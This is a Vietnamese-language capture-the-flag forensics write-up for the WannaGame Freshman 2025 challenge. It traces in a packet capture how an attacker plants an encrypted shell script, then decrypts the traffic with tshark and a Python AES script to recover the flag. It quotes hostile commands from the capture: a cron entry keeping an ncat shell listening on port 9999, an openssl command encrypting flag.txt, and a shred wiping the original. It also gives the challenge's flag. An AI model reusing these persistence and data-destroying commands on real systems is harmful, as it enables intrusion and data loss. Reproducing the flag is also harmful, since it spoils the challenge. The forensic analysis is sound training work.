# WannaGame_Freshman_2025 - waiter!!! waiter!!! there's a horse in my soup!!!

## Description

<img width="1237" height="317" alt="image" src="https://github.com/user-attachments/assets/91482139-7a99-4b5b-a39f-18453c043cf7" />

Bài toán cấp các artifacts trên máy nạn nhân

<img width="771" height="101" alt="image" src="https://github.com/user-attachments/assets/1cf092a6-db3d-4b4c-bb03-779c3b4ebe6b" />

Mở `capture.pcapng`, cần quan tâm tới conversation giữa 2 IP `10.0.2.2` và `10.0.2.15` vì có dấu hiệu truyền lượng data qua lại cao bất thường.

<img width="1086" height="160" alt="image" src="https://github.com/user-attachments/assets/6ec391a4-e432-46fb-86e4-95bc26749f3a" />

# Code injection

Tại gói tin thứ 6 và 37 có HTTP POST request cần kiểm tra, lần lượt thuộc TCP stream 0 và 2

Tại TCP stream 0, `10.0.2.2` có dấu hiệu injection code đến nạn nhân `10.0.2.15` với `revshell.sh`. 

Khi phân tích `revshell.sh`, chương trình này có chức năng encrypt các gói tin, luồng giao tiếp giữa attacker (`10.0.2.2`) và nạn nhân (`10.0.2.15`) 
bằng thuật toán mã hóa aes-128-ecb.

Vì `KEY="$(printf "helloguysitsmehorsehorse" | md5sum | awk '{print $1}')"` (dựa vào `revshell.sh`), ta có thể decrypt luồng giao tiếp giữa 2 máy.

<img width="959" height="819" alt="image" src="https://github.com/user-attachments/assets/61437401-986e-4e0c-a55f-62cb5574d407" />

Tại TCP stream 2, 

<img width="1909" height="1040" alt="image" src="https://github.com/user-attachments/assets/5895e87c-2fcc-4709-88cc-3bcc571e5a36" />

`* * * * * /usr/bin/chmod +x /tmp/revshell.sh && /usr/bin/ncat -k -l 9999 -e /tmp/revshell.sh > /dev/null 2>&1` 

Script trên có tác dụng thiết lập và duy trì sự kết nối tới TCP port 9999 của máy nạn nhân, tự nhận các payload (input) từ attacker và gửi output trả về máy attacker một cách âm thầm (input và output đã được mã hóa thông qua `revshell.sh`).

## Remote code execution

Từ TCP stream thứ 4 trở đi, có dấu hiệu của tấn công RCE (remote code execution), chứa payloads. Bởi vì attacker (`10.0.2.2`) kết nối tới port 9999 của nạn nhân.

<img width="1866" height="596" alt="image" src="https://github.com/user-attachments/assets/3e1f3b86-da4d-443b-96bb-4b3da7232423" />

Chú ý đến TCP stream 9, xem attacker đã RCE lệnh gì

Sử dụng `tshark` để capture payload tại mỗi TCP stream đã bị mã hóa, cùng với script để giải mã payload với thuật toán AES-ECB
```
$ tshark -r capture.pcapng -Y "tcp.stream == 9 && ip.src == 10.0.2.2 && frame.number >= 66 && tcp.len > 0" -T fields -e tcp.payload | tr -d '[:space:]' > encrypted_payload.txt
```

```python
import base64 
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad,unpad


# KEY="$(printf "helloguysitsmehorsehorse" | md5sum | awk '{print $1}')
key = bytes.fromhex('d17e6bddd0754693f07ac93e40650719')

def decrypt(enc):
    enc = base64.b64decode(enc)
    cipher = AES.new(key, AES.MODE_ECB)
    return unpad(cipher.decrypt(enc),16)


with open("encrypted_payload.txt", "r") as f:
    data = f.read().strip()
    D = (bytes.fromhex(data)).decode("utf-8", "ignore")
    decrypted = decrypt(D)
    print(decrypted.decode("utf-8", "ignore"))
```
Output:
```
KEY=$(printf "%s|%s|%s" "$USER" "$(hostname)" "toiyeuphunu" | md5sum | awk '{print $1}') && openssl aes-128-ecb -K "$KEY" -in flag.txt -out flag.txt.enc
```

Vậy KEY dùng để mã hóa `flag.txt` thành `flag.txt.enc` được tính như trên, nên ta cần giá trị `$USER` và `$(hostname)` trên máy nạn nhân để giải mã `flag.txt.enc`.
Không thể truy cập `flag.txt` bởi vì đã bị xóa và không thể khôi phục sau khi execute lệnh `shred -vz --remove flag.txt` (sau khi được giải mã như cách trên) tại TCP stream thứ 11.

Vậy `$USER` và  `$(hostname)` kiếm ở đâu?

Tại TCP stream 4 sau khi giải mã
```
$ whoami
root
```
Vậy `$USER` là `root`

`$(hostname)` kiếm tại `HorseHeist\Evidence\HorseHeist\etc\hostname`, có giá trị là `very_strong_computer_for_horses`

Vậy có được `KEY=681237610f8b6c144388ec4cf11b3431`

Tiến hành giải mã 

<img width="1533" height="662" alt="image" src="https://github.com/user-attachments/assets/1497fa26-4348-4673-aaa8-fbc85c5577db" />

Flag: `W1{h0ns3_hon53_4tt4ck_0r_g1_d0_t0i_k0_bi3t_1259idkanything}`




